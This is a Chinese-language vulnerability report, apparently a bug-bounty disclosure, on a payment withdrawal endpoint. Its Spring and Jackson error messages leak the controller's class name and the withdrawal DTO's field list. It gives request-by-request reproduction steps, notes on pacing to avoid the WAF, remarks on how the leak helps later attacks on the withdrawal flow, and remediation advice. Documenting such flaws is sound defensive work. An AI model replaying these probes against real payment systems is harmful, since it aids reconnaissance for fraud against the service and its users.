# 连连支付 /lianlianpay/withdrawal：异常回显泄漏控制器全限定名与提现 DTO 字段清单

## 一句话

任意已登录普通用户（admin=false）向 `/lianlianpay/withdrawal` 发空 body，Spring 的 `MissingServletRequestBodyException` 会把**控制器全限定类名 + 方法签名 + 请求 DTO 全限定类名**原样回显；再提交一个错误字段，Jackson `UnrecognizedPropertyException` 又会吐出该 DTO 的**完整属性清单**（`amount` / `password` / `randomKey` / `returnUrl`）。等于对外公开提现接口的真实入参结构和内部包命名空间，可免猜字段直接与提现链路交互。

本次仅验证到业务闸（"请先开通连连账户"），未发生任何资金操作。

## 前置条件

- 一枚任意普通用户的有效 accessToken（`admin=false` 即可，无需实名、无需管理员）。
- 请求带 `Content-Type: application/json` 才会走到 Jackson 反序列化；空 body 则触发 `MissingServletRequestBody`。
- 匿名请求会被全局过滤器拦成统一 401 页，拿不到异常信息——必须先有登录态。

## 复现步骤

### 0) 基线：确认 token 是普通用户

```http
GET /user/my HTTP/1.1
Host: <TARGET>
Authorization: Bearer <REDACTED>
```

判据：`200`，JSON 含 `"id":"<uid>"`、`"admin":false`、余额字段等。

阴性对照（可选）：无 Authorization 打任意受保护接口，应得统一 401 页（如 `845` 字节、含静态 401 图片），无内部信息。

### 1) 空 body → 泄漏控制器与 DTO 全限定名

```http
POST /lianlianpay/withdrawal HTTP/1.1
Host: <TARGET>
Authorization: Bearer <REDACTED>
Content-Length: 0
```

判据：

```http
HTTP 500
{"code":-1,"error":"The system is busy, please try again later.",
 "message":"Required request body is missing: public java.lang.Object com.izouma.nineth.web.pay.LianLianPayController.withdrawal(com.izouma.nineth.dto.pay.WalletWithdrawApplyReq)"}
```

得到：控制器 `com.izouma.nineth.web.pay.LianLianPayController`、方法 `withdrawal`、请求 DTO `com.izouma.nineth.dto.pay.WalletWithdrawApplyReq`。

### 2) 错误字段 → 泄漏 DTO 完整属性清单

```http
POST /lianlianpay/withdrawal HTTP/1.1
Host: <TARGET>
Authorization: Bearer <REDACTED>
Content-Type: application/json

{"amount":"999999","passwordElementToken":"0123456789abcdef0123456789abcdef"}
```

判据：

```http
HTTP 500
JSON parse error: Unrecognized field "passwordElementToken"
(class com.izouma.nineth.dto.pay.WalletWithdrawApplyReq), not marked as ignorable
... (4 known properties: "amount", "password", "randomKey", "returnUrl")
```

注意：前端包里登记的是 `passwordElementToken`，后端 DTO 实际是 `password` —— 前后端字段漂移，正好被异常回显暴露。

### 3) 用泄漏字段越过结构校验，观察业务闸

```http
POST /lianlianpay/withdrawal HTTP/1.1
Host: <TARGET>
Authorization: Bearer <REDACTED>
Content-Type: application/json

{"amount":"999999","password":"x","randomKey":"y","returnUrl":"https://example.com/"}
```

判据：`500 {"code":-1,"error":"请先开通连连账户"}` —— 说明已通过 DTO 结构校验进入业务层，卡在开户/实名闸。

补充观察（同一 token）：

- `{}` → `500 {"code":-1,"error":"parameter validation failed","message":"参数校验失败：must not be blank；must not be blank；must not be null；"}`
- `amount=0` → `参数校验失败：must be greater than or equal to 0.01；`
- `POST /lianlianpay/openAcct` 空体 → `500 {"code":-1,"error":"用户未通过实名认证"}`
- `POST /lianlianpay/applyPasswordElementToken {"amount":"0.01","scene":"cashout_password"}` → `500 {"code":-1,"error":"请先完成实名认证"}`

## 判定逻辑

| 观察 | 结论 |
|---|---|
| 空 body 回显控制器全限定名 + 方法签名 + DTO 类名 | 异常处理未脱敏，泄漏实现结构 |
| 错误字段回显 "4 known properties: amount/password/randomKey/returnUrl" | 提现 DTO 字段清单完全暴露 |
| 补全 4 字段后错误变为业务提示（"请先开通连连账户"） | 已越过结构校验，证明字段清单真实可用 |
| 匿名同接口 → 401 统一页 | 泄漏依赖登录态，非公开未授权 |

## 失败常见原因

1. **拿不到异常文本**：目标可能全局异常处理器已改成统一文案 / 关闭 `include-message`，此时只会看到 `500` 无细节，不代表接口不存在。
2. **用匿名请求测**：会被过滤器 401 拦掉，看不到 Spring 异常；必须有普通用户 token。
3. **没带 `Content-Type: application/json`**：可能走不到 Jackson，触发不了 `UnrecognizedPropertyException`。
4. **空 body 但不带 `Content-Length: 0`**：部分网关会挂起或返回 400，需显式声明长度。
5. **字段名猜错方向**：不要照前端包里的 `passwordElementToken` 猜，本文证明后端是 `password`；以异常回显的 known properties 为准。
6. **频率/风控**：连续 500 可能触发 WAF，建议请求间隔 ≥3s、不重试超时端点。

## 影响与定级

泄漏的是内部包名、控制器方法签名、提现 DTO 字段结构，属于实现细节暴露；本身不直接造成资金变动，故定 low。但它显著降低后续打提现链路的成本（免猜字段、直接对业务闸做探测），在组合利用中价值高于普通信息泄漏。

## 修复视角

- 全局异常处理统一返回泛化文案，禁止把 `exception.getMessage()` 拼进响应；Jackson 关闭 `FAIL_ON_UNKNOWN_PROPERTIES` 或映射为统一参数错误。
- 生产环境关闭 `server.error.include-message` / stacktrace。
- 前端与后端 DTO 字段对齐，避免 `passwordElementToken` vs `password` 漂移。